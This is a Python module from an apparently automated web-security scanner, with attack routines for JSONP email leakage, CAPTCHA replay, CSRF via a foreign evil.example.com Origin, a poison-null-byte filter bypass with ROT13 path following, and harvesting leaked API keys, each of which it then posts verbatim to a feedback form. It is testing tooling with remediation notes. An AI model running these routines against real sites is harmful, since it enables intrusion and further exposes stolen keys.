"""Finishers V — completions for suspected-but-unproven surface.

Each module converts a lead class into demonstrated proof on an account
we own, or stays silent:

* **JsonpEmailLeak** — identity endpoints that honour ``?callback=``
  wrap the victim's email in JSONP any cross-origin page can read.
* **CaptchaReuse** — one solved CAPTCHA replayed for many submissions:
  anti-automation that never invalidates its challenge.
* **CsrfProfileProof** — profile mutation accepted with a foreign
  Origin/Referer and no token, verified by readback, then restored.
* **NestedRot13** — hidden word-paths discovered in served JS, ROT13
  transformed and followed (encoding is not access control).
* **LeakedApiKeyDisclosure** — API keys found in content the target
  itself serves, filed back through its feedback channel verbatim.
"""

from __future__ import annotations

import json
import re
import secrets as _secrets

from ..attack import AttackContext, AttackModule, register
from ..findings import Evidence, Finding
from .finishers3 import _fresh_user_headers
from .finishers4 import _captcha_solved, _feedback
from .hidden import _api_accepted, _base, _json, _rot13


@register
class JsonpEmailLeak(AttackModule):
    name = "jsonp_email_leak"
    description = ("Identity endpoints honouring ?callback= leak the "
                   "logged-in user's email to any cross-origin page "
                   "via JSONP.")
    category = "sensitive-data"
    owasp = ["A02"]
    default_severity = "medium"

    _WHOAMI = ("/rest/user/whoami", "/api/whoami", "/whoami",
               "/rest/user/current", "/api/current-user")

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        headers, _token = _fresh_user_headers(ctx, base)
        if not headers:
            return []
        cb = "zdcb" + _secrets.token_hex(3)
        for path in self._WHOAMI:
            r = ctx.client.get(f"{base}{path}?callback={cb}",
                               headers=headers)
            if r is None or r.status_code != 200:
                continue
            body = r.text or ""
            # Proof: our callback wraps JSON containing an email — a
            # cross-origin <script> tag would receive exactly this.
            if (cb + "(") in body and "@" in body:
                return [Finding(
                    title="Email leak via JSONP callback on identity "
                          "endpoint (confirmed)",
                    severity="medium", category="sensitive-data",
                    endpoint=base + path,
                    description=(
                        f"`{path}?callback={cb}` returns the logged-in "
                        "user's identity (including email) wrapped in "
                        "the caller-chosen callback. Any website can "
                        "load this as a script with the victim's "
                        "cookies and read their email — JSONP on an "
                        "authenticated identity endpoint is a "
                        "cross-origin data leak."),
                    remediation="Never honour JSONP callbacks on "
                                "authenticated endpoints; return plain "
                                "JSON with CORS allow-listing.",
                    evidence=Evidence(
                        method="GET",
                        url=f"{base}{path}?callback={cb}",
                        status=200, response_headers=dict(r.headers),
                        response_body=body[:400]),
                    confidence="confirmed",
                    tags=["jsonp", "email-leak", "a02"])]
        return []


@register
class CaptchaReuse(AttackModule):
    name = "captcha_reuse"
    description = ("One solved CAPTCHA replayed across many rapid "
                   "submissions — the challenge is never invalidated.")
    category = "identification-and-authentication"
    owasp = ["A07"]
    default_severity = "medium"

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        cap = _captcha_solved(ctx, base)
        if cap is None:
            return []
        accepted = 0
        for i in range(10):
            payload = {**cap, "comment": f"automation reuse check {i}",
                       "rating": 3}
            r = ctx.client.post(base + "/api/Feedbacks", json=payload)
            if _api_accepted(r):
                accepted += 1
        if accepted >= 10:
            return [Finding(
                title="CAPTCHA bypass — single solved challenge "
                      "accepted 10 times (confirmed)",
                severity="medium",
                category="identification-and-authentication",
                endpoint=base + "/api/Feedbacks",
                description=(
                    "One CAPTCHA solution (same captchaId + answer) "
                    "was accepted for 10 rapid feedback submissions. "
                    "The challenge is never invalidated after use, "
                    "so a single solve unlocks unlimited automated "
                    "posting."),
                remediation="Invalidate each CAPTCHA on first use and "
                            "rate-limit submissions per identity/IP.",
                evidence=Evidence(
                    method="POST", url=base + "/api/Feedbacks",
                    status=201,
                    request_body="same captchaId/answer x10",
                    response_headers={},
                    response_body=f"{accepted}/10 submissions accepted"),
                confidence="confirmed",
                tags=["captcha", "captcha-bypass", "anti-automation",
                      "a07"])]
        return []


@register
class CsrfProfileProof(AttackModule):
    name = "csrf_profile_proof"
    description = ("Profile mutation accepted from a foreign Origin "
                   "with no anti-CSRF token, verified by readback.")
    category = "client-side"
    owasp = ["A01"]
    default_severity = "medium"

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        headers, _token = _fresh_user_headers(ctx, base)
        if not headers:
            return []
        marker = "zdcsrf" + _secrets.token_hex(3)
        foreign = {**headers,
                   "Origin": "https://evil.example.com",
                   "Referer": "https://evil.example.com/attack.html",
                   "Content-Type": "application/x-www-form-urlencoded"}
        r = ctx.client.post(base + "/profile",
                            data={"username": marker},
                            headers=foreign)
        if r is None or r.status_code >= 400:
            return []
        # Readback on the server-rendered profile page (whoami
        # does not echo username on every app).
        who = ctx.client.get(base + "/profile", headers=headers)
        body = who.text if who is not None else ""
        if marker not in body:
            who = ctx.client.get(base + "/rest/user/whoami",
                                 headers=headers)
            body = who.text if who is not None else ""
        if marker not in body:
            return []
        # Restore a neutral username on our own throwaway account.
        ctx.client.post(base + "/profile",
                        data={"username": "zdcsrf-restored"},
                        headers=foreign)
        return [Finding(
            title="CSRF — profile username changed from foreign "
                  "Origin without token (confirmed)",
            severity="medium", category="csrf",
            endpoint=base + "/profile",
            description=(
                "POST /profile accepted a username change carrying "
                "a foreign Origin/Referer and no anti-CSRF token; "
                "profile readback showed the attacker-chosen "
                f"username ({marker}). A malicious page can mutate "
                "a logged-in victim's profile cross-site."),
            remediation="Require synchronizer tokens (or strict "
                        "Origin checks) on state-changing requests; "
                        "SameSite=Lax/Strict session cookies.",
            evidence=Evidence(
                method="POST", url=base + "/profile",
                status=r.status_code,
                request_body=f"username={marker} (Origin: "
                             "https://evil.example.com)",
                response_headers=dict(r.headers),
                response_body=body[:400]),
            confidence="confirmed",
            tags=["csrf", "profile", "a01"])]


@register
class NestedRot13(AttackModule):
    name = "nested_rot13"
    description = ("Encoded pointers in leaked files: base64 blobs "
                   "decode to ROT13 word-paths; transform and follow "
                   "to the nested resource.")
    category = "sensitive-data"
    owasp = ["A01"]
    default_severity = "medium"

    _WORD_PATH = re.compile(r"/[a-z]{2,}(?:/[a-z]{2,}){4,}")
    _B64 = re.compile(r"\b([A-Za-z0-9+/]{24,}={0,2})\b")
    # Leaked-file shelves worth reading directly: worker transcripts
    # start empty, so transcript-only digging starves in parallel.
    _SHELVES = ("/ftp/", "/files/", "/uploads/", "/static/")

    def _leaked_bodies(self, ctx, base):
        bodies = []
        for rec in getattr(ctx.client, "transcript", []) or []:
            if getattr(rec, "status", 0) == 200:
                bodies.append(getattr(rec, "response_body", "") or "")
        for shelf in self._SHELVES:
            r = ctx.client.get(base + shelf)
            if r is None or r.status_code != 200:
                continue
            names = re.findall(r'href="([^"]+)"', r.text or "")
            for name in names[:30]:
                if not re.search(r"\.(?:gg|md|txt|bak|yml|yaml)$",
                                 name, re.I):
                    continue
                # Poison-null-byte shape passes extension filters on
                # shelves that only allow .md/.pdf.
                for suffix in ("", "%2500.md"):
                    fr = ctx.client.get(base + shelf + name + suffix)
                    if fr is not None and fr.status_code == 200 \
                            and fr.text and "Only .md" not in fr.text:
                        bodies.append(fr.text)
                        break
        return bodies

    def run(self, ctx: AttackContext) -> list[Finding]:
        import base64 as _b64
        import binascii as _binascii
        base = _base(ctx.client)
        root = ctx.client.get(base + "/")
        root_body = root.text if root is not None else ""
        candidates: set[str] = set()
        for body in self._leaked_bodies(ctx, base):
            candidates.update(self._WORD_PATH.findall(body))
            for blob in self._B64.findall(body)[:20]:
                try:
                    decoded = _b64.b64decode(
                        blob + "=" * (-len(blob) % 4)).decode(
                        "utf-8", "replace")
                except (_binascii.Error, ValueError):
                    continue
                candidates.update(self._WORD_PATH.findall(decoded))
        for path in sorted(candidates)[:40]:
            nested = _rot13(path)
            if nested == path:
                continue
            r = ctx.client.get(base + nested)
            if r is None or r.status_code != 200 or not (r.text or "").strip():
                continue
            if root_body and r.text == root_body:
                continue  # SPA shell fallback, not a nested resource
            return [Finding(
                title=f"Nested secret: ROT13 of encoded pointer "
                      f"{path} resolves to live content (confirmed)",
                severity="medium", category="sensitive-data",
                endpoint=base + nested,
                description=(
                    f"An encoded pointer in a leaked file decodes "
                    f"to `{path}`; ROT13-transforming it gives "
                    f"`{nested}`, which serves live content. "
                    "Encoding a location is not protecting it."),
                remediation="Remove hidden resources from the web "
                            "root; require authentication instead of "
                            "obscurity.",
                evidence=Evidence(
                    method="GET", url=base + nested, status=200,
                    response_headers=dict(r.headers),
                    response_body=(r.text or "")[:400]),
                confidence="confirmed",
                tags=["rot13", "nested-secret", "easter-egg", "a01"])]
        return []


_API_KEY_ASSIGN = re.compile(
    r"(?i)(?:api[_-]?key|apikey|access[_-]?key)\s*[:=]\s*"
    r"[\"']?([A-Za-z0-9_\-]{24,64})[\"']?")


@register
class LeakedApiKeyDisclosure(AttackModule):
    name = "leaked_api_key_disclosure"
    description = ("API keys in content the target itself serves, "
                   "filed back verbatim through its feedback channel.")
    category = "sensitive-data"
    owasp = ["A02"]
    default_severity = "high"

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        seen: set[str] = set()
        for rec in getattr(ctx.client, "transcript", []) or []:
            body = getattr(rec, "response_body", "") or ""
            url = getattr(rec, "url", "") or ""
            if getattr(rec, "status", 0) != 200 or not body:
                continue
            for key in _API_KEY_ASSIGN.findall(body):
                if key in seen or len(set(key)) < 8:
                    continue  # placeholder-shaped, not a real key
                seen.add(key)
                filed = _feedback(
                    ctx, base,
                    f"Your API key is leaked in served content "
                    f"({url}): {key} — rotate it immediately.")
                return [Finding(
                    title="Leaked API key in served content"
                          + (" — disclosure filed via feedback"
                             if filed else " (confirmed)"),
                    severity="high", category="sensitive-data",
                    endpoint=url or base + "/",
                    description=(
                        f"Content served by the target ({url}) "
                        "contains an API key assignment with a "
                        f"{len(key)}-character key. Anyone can "
                        "extract and abuse it."
                        + (" The exact key was filed through the "
                           "product's feedback channel."
                           if filed else "")),
                    remediation="Remove keys from served content; "
                                "rotate the leaked key; use a "
                                "secrets manager.",
                    evidence=Evidence(
                        method="GET", url=url or base + "/",
                        status=200, response_headers={},
                        response_body=f"api key assignment present "
                                      f"(len {len(key)}, redacted)"),
                    confidence="confirmed",
                    tags=["leaked-api-key", "secrets", "a02"])]
        return []
